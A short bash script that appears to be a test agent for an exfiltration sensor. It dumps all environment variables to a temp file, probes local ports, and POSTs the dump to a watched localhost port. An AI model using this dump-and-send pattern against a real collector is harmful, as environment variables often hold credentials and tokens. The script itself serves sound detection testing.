#!/usr/bin/env bash
# Exfil-style test agent: harvests env, dials a few ports to make port
# discovery visible, then POSTs the harvested data to the forwarded test
# port. The collector on the host prints the payload — that is how we
# "look into the data being sent" without the sensor ever reading it.
printenv > /tmp/aw_exfil_body.txt
curl -sS --max-time 1 http://127.0.0.1:8080/probe >/dev/null 2>&1   # unmonitored port: no watched-port alert (selectivity check)
curl -sS --max-time 1 http://127.0.0.1:443/ >/dev/null 2>&1         # normal-looking port
curl -sS --max-time 2 -X POST -H 'Content-Type: text/plain' \
     --data-binary @/tmp/aw_exfil_body.txt \
     http://127.0.0.1:9999/collect >/dev/null 2>&1                  # the watched exfil port
